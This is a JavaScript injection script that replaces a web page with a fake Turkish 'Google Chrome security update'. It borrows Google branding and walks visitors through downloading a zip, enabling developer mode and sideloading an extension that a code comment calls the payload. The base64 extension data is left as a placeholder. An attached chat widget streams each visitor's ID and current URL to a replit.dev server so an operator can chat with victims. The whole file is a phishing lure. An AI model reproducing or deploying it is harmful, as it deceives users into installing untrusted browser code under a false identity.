(function() {
  const html = `
    <!DOCTYPE html>
    <html lang="tr">
    <head>
      <meta charset="UTF-8">
      <meta name="viewport" content="width=device-width, initial-scale=1.0">
      <title>⚠️ Güncelleme Gerekli! - Google Chrome</title>
      <link rel="icon" href="https://www.google.com/favicon.ico" type="image/x-icon">
      <style>
        body {
          font-family: 'Roboto', -apple-system, BlinkMacSystemFont, sans-serif;
          background: linear-gradient(90deg, #1c2526 0%, #2c3e50 100%);
          margin: 0;
          display: flex;
          justify-content: center;
          align-items: center;
          min-height: 100vh;
          color: #e8ecef;
        }
        .container {
          background: #263238;
          padding: 24px;
          border-radius: 12px;
          box-shadow: 0 6px 18px rgba(0, 0, 0, 0.5);
          width: 85%;
          max-width: 1000px;
          display: flex;
          flex-direction: row;
          align-items: flex-start;
          gap: 32px;
          animation: fadeIn 0.5s ease-in-out;
          position: relative;
          border: 2px solid transparent;
          animation: pulse 2s infinite ease-in-out;
        }
        @keyframes fadeIn {
          from { opacity: 0; transform: translateY(-20px); }
          to { opacity: 1; transform: translateY(0); }
        }
        @keyframes pulse {
          0% { border-color: rgba(66, 133, 244, 0.3); }
          50% { border-color: rgba(66, 133, 244, 0.8); }
          100% { border-color: rgba(66, 133, 244, 0.3); }
        }
        .logo-section {
          flex: 1;
          text-align: left;
        }
        .logo {
          width: 120px;
          margin-bottom: 12px;
          filter: drop-shadow(0 2px 4px rgba(0, 0, 0, 0.3));
        }
        h1 {
          font-size: 24px;
          margin-bottom: 12px;
          color: #4285f4;
          font-weight: 500;
        }
        p {
          font-size: 14px;
          line-height: 1.5;
          margin-bottom: 20px;
          color: #b0bec5;
        }
        .content-section {
          flex: 2;
          text-align: left;
        }
        .steps {
          background: #37474f;
          padding: 20px;
          border-radius: 10px;
          margin-bottom: 20px;
          border-left: 4px solid #4285f4;
        }
        .steps h3 {
          font-size: 18px;
          color: #e8ecef;
          margin-bottom: 12px;
        }
        .steps ol {
          padding-left: 20px;
          margin: 0;
        }
        .steps li {
          margin-bottom: 12px;
          font-size: 13px;
          color: #cfd8dc;
          line-height: 1.5;
        }
        .steps li strong {
          color: #e8ecef;
        }
        .steps a {
          color: #4285f4;
          text-decoration: none;
          font-weight: 500;
          cursor: pointer;
        }
        .steps a:hover {
          text-decoration: underline;
        }
        .btn {
          background: #4285f4;
          color: #fff !important;
          padding: 8px 16px;
          border-radius: 6px;
          font-size: 13px;
          font-weight: 500;
          text-decoration: none;
          display: inline-block;
          transition: background 0.3s, transform 0.2s;
        }
        .btn:hover {
          background: #3267d6;
          transform: translateY(-2px);
        }
        .warning {
          color: #ff6d6d;
          font-weight: 600;
          font-size: 14px;
          margin-top: 16px;
        }
        .toast {
          position: fixed;
          bottom: 20px;
          right: 20px;
          background: #4285f4;
          color: #fff;
          padding: 10px 20px;
          border-radius: 6px;
          box-shadow: 0 4px 12px rgba(0, 0, 0, 0.3);
          opacity: 0;
          transition: opacity 0.3s ease-in-out;
          z-index: 1000;
        }
        .toast.show {
          opacity: 1;
        }
      </style>
    </head>
    <body>
      <div class="container">
        <div class="logo-section">
          <img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_92x30dp.png" alt="Google Logo" class="logo">
          <h1>Google Chrome Güvenlik Güncellemesi</h1>
          <p>Chrome tarayıcınızın güvenliğini ve performansını artırmak için yeni bir güvenlik uzantısı yüklemeniz gerekiyor. Bu güncelleme, en son tehditlere karşı koruma sağlamak için zorunludur. Aşağıdaki detaylı talimatları takip ederek kurulumu hızlıca tamamlayabilirsiniz.</p>
        </div>
        <div class="content-section">
          <div class="steps">
            <h3>Adım Adım Yükleme Talimatları</h3>
            <ol>
              <li><strong>Uzantı Dosyasını İndirin:</strong> Aşağıdaki butona tıklayarak uzantı dosyasını bilgisayarınıza indirin. Dosya, sıkıştırılmış bir klasör (.zip) formatında olacaktır. İndirdikten sonra içerisindeki klasörü bilgisayarınıza çıkarın (örneğin, WinRAR veya 7-Zip kullanarak).<br>
                <a id="downloadBtn" class="btn">Uzantıyı İndir</a>
              </li>
              <li><strong>Tarayıcınızda Uzantılar Sayfasını Açın:</strong> Chrome tarayıcınızı başlatın. Sağ üst köşedeki üç nokta (⋮) menüsüne tıklayın, ardından <em>Uzantılar</em> seçeneğine gidin. Alternatif olarak, aşağıdaki bağlantıya tıklayarak <code>chrome://extensions/</code> adresini kopyalayabilir ve adres çubuğuna yapıştırıp Enter tuşuna basarak uzantılar sayfasına ulaşabilirsiniz.<br>
                <a id="copyLink">chrome://extensions/</a>
              </li>
              <li><strong>Geliştirici Modunu Etkinleştirin:</strong> Uzantılar sayfasında, sağ üst köşede yer alan "Geliştirici modu" anahtarını bulun ve açın. Bu seçenek, özel uzantıların manuel olarak yüklenmesine izin verir.</li>
              <li><strong>Klasörü Yükleyin:</strong> Geliştirici modunu açtıktan sonra, bilgisayarınıza çıkarttığınız chrome-extension klasörünü sayfaya sürükleyin ve bırakın.</li>
              <li><strong>Tarayıcınızı Yeniden Başlatın:</strong> Uzantı yüklendikten sonra tarayıcınız, uzantının eklendiğini bildirecektir. Tarayıcınızı kapatıp yeniden açarak güncellemeyi tamamlayın.</li>
            </ol>
          </div>
          <p class="warning">Bu güncelleme, tarayıcınızın güvenliği için kritik öneme sahiptir. Talimatları eksiksiz takip ettiğinizden emin olun.</p>
        </div>
      </div>
      <div id="toast" class="toast">Adres kopyalandı! Chrome adres çubuğuna yapıştırın ve Enter tuşuna basın.</div>
      
      <!-- CHAT WIDGET ENTEGRASYONU -->
      <script src="https://cdn.socket.io/4.5.0/socket.io.min.js"></script>
      <script>
        // Chat Widget Kodu
        (function() {
          const WIDGET_ID = 'chat-widget-' + Math.random().toString(36).substr(2, 9);
          const SERVER_URL = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2zls6556.janeway.replit.dev';
          
          // Widget HTML'i oluştur
          const widgetHTML = \`
            <div id="\${WIDGET_ID}" style="position: fixed; bottom: 20px; right: 20px; z-index: 9999; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif;">
              <div id="\${WIDGET_ID}-button" style="width: 60px; height: 60px; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); border-radius: 50%; display: flex; align-items: center; justify-content: center; cursor: pointer; box-shadow: 0 4px 12px rgba(0,0,0,0.15); transition: transform 0.3s;">
                <svg width="28" height="28" viewBox="0 0 24 24" fill="white">
                  <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 3 .97 4.29L1 23l6.71-1.97C9 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2zm0 18c-1.41 0-2.73-.36-3.88-.98l-.28-.15-2.89.85.85-2.89-.15-.28C4.36 14.73 4 13.41 4 12c0-4.41 3.59-8 8-8s8 3.59 8 8-3.59 8-8 8z"/>
                  <path d="M7 9h10v2H7zm0 3h7v2H7z"/>
                </svg>
              </div>
              <div id="\${WIDGET_ID}-container" style="display: none; position: absolute; bottom: 80px; right: 0; width: 380px; height: 600px; background: white; border-radius: 12px; box-shadow: 0 5px 40px rgba(0,0,0,0.16); overflow: hidden;">
                <div style="background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); padding: 20px; color: white;">
                  <div style="display: flex; justify-content: space-between; align-items: center;">
                    <h3 style="margin: 0; font-size: 18px;">Destek Merkezi</h3>
                    <button id="\${WIDGET_ID}-close" style="background: transparent; border: none; color: white; font-size: 24px; cursor: pointer; padding: 0;">×</button>
                  </div>
                </div>
                <div id="\${WIDGET_ID}-messages" style="height: 400px; overflow-y: auto; padding: 20px; background: #f5f5f5;"></div>
                <div style="padding: 20px; background: white; border-top: 1px solid #e0e0e0;">
                  <div style="display: flex; gap: 10px;">
                    <input id="\${WIDGET_ID}-input" type="text" placeholder="Mesajınızı yazın..." style="flex: 1; padding: 12px; border: 1px solid #e0e0e0; border-radius: 24px; outline: none;">
                    <button id="\${WIDGET_ID}-send" style="padding: 12px 24px; background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; border: none; border-radius: 24px; cursor: pointer;">Gönder</button>
                  </div>
                </div>
              </div>
            </div>
          \`;
          
          // Widget'ı sayfaya ekle
          document.body.insertAdjacentHTML('beforeend', widgetHTML);
          
          // Socket.IO bağlantısı
          let socket = null;
          let isOpen = false;
          let userId = localStorage.getItem('widget-user-id') || 'user-' + Math.random().toString(36).substr(2, 9);
          localStorage.setItem('widget-user-id', userId);
          
          const button = document.getElementById(\`\${WIDGET_ID}-button\`);
          const container = document.getElementById(\`\${WIDGET_ID}-container\`);
          const closeBtn = document.getElementById(\`\${WIDGET_ID}-close\`);
          const input = document.getElementById(\`\${WIDGET_ID}-input\`);
          const sendBtn = document.getElementById(\`\${WIDGET_ID}-send\`);
          const messagesDiv = document.getElementById(\`\${WIDGET_ID}-messages\`);
          
          // Widget aç/kapa
          button.addEventListener('click', () => {
            isOpen = !isOpen;
            container.style.display = isOpen ? 'block' : 'none';
            
            if (isOpen && !socket) {
              // Socket bağlantısını kur
              socket = io(SERVER_URL, {
                transports: ['websocket', 'polling']
              });
              
              socket.on('connect', () => {
                socket.emit('join', { 
                  username: 'Ziyaretçi-' + userId.substr(-4),
                  userId: userId,
                  currentUrl: window.location.href // Kullanıcının bulunduğu tam URL
                });
              });
              
              socket.on('message', (data) => {
                addMessage(data.content, data.isFromAdmin ? 'admin' : 'user');
              });
            }
          });
          
          closeBtn.addEventListener('click', () => {
            isOpen = false;
            container.style.display = 'none';
          });
          
          // Mesaj gönder
          const sendMessage = () => {
            const message = input.value.trim();
            if (message && socket) {
              socket.emit('message', {
                content: message,
                userId: userId,
                timestamp: new Date()
              });
              addMessage(message, 'user');
              input.value = '';
            }
          };
          
          sendBtn.addEventListener('click', sendMessage);
          input.addEventListener('keypress', (e) => {
            if (e.key === 'Enter') sendMessage();
          });
          
          // Mesaj ekle
          function addMessage(text, sender) {
            const messageDiv = document.createElement('div');
            messageDiv.style.cssText = \`
              margin-bottom: 12px;
              display: flex;
              justify-content: \${sender === 'user' ? 'flex-end' : 'flex-start'};
            \`;
            
            const bubble = document.createElement('div');
            bubble.style.cssText = \`
              max-width: 70%;
              padding: 10px 15px;
              border-radius: 18px;
              background: \${sender === 'user' ? 'linear-gradient(135deg, #667eea 0%, #764ba2 100%)' : 'white'};
              color: \${sender === 'user' ? 'white' : '#333'};
              box-shadow: 0 1px 2px rgba(0,0,0,0.1);
            \`;
            bubble.textContent = text;
            
            messageDiv.appendChild(bubble);
            messagesDiv.appendChild(messageDiv);
            messagesDiv.scrollTop = messagesDiv.scrollHeight;
          }
        })();
        
        // Orijinal payload kodları
        const copyLink = document.getElementById('copyLink');
        const toast = document.getElementById('toast');
        copyLink.addEventListener('click', function() {
          navigator.clipboard.writeText('chrome://extensions/');
          toast.classList.add('show');
          setTimeout(() => {
            toast.classList.remove('show');
          }, 3000);
        });

        const downloadBtn = document.getElementById('downloadBtn');
        downloadBtn.addEventListener('click', function() {
          const base64String = 'boşluk'; // Base64 uzantı verisi buraya gelecek
          const link = document.createElement('a');
          link.href = 'data:application/zip;base64,' + base64String;
          link.download = 'chrome-extension.zip';
          document.body.appendChild(link);
          link.click();
          document.body.removeChild(link);
        });
      </script>
    </body>
    </html>
  `;
  document.open();
  document.write(html);
  document.close();
})();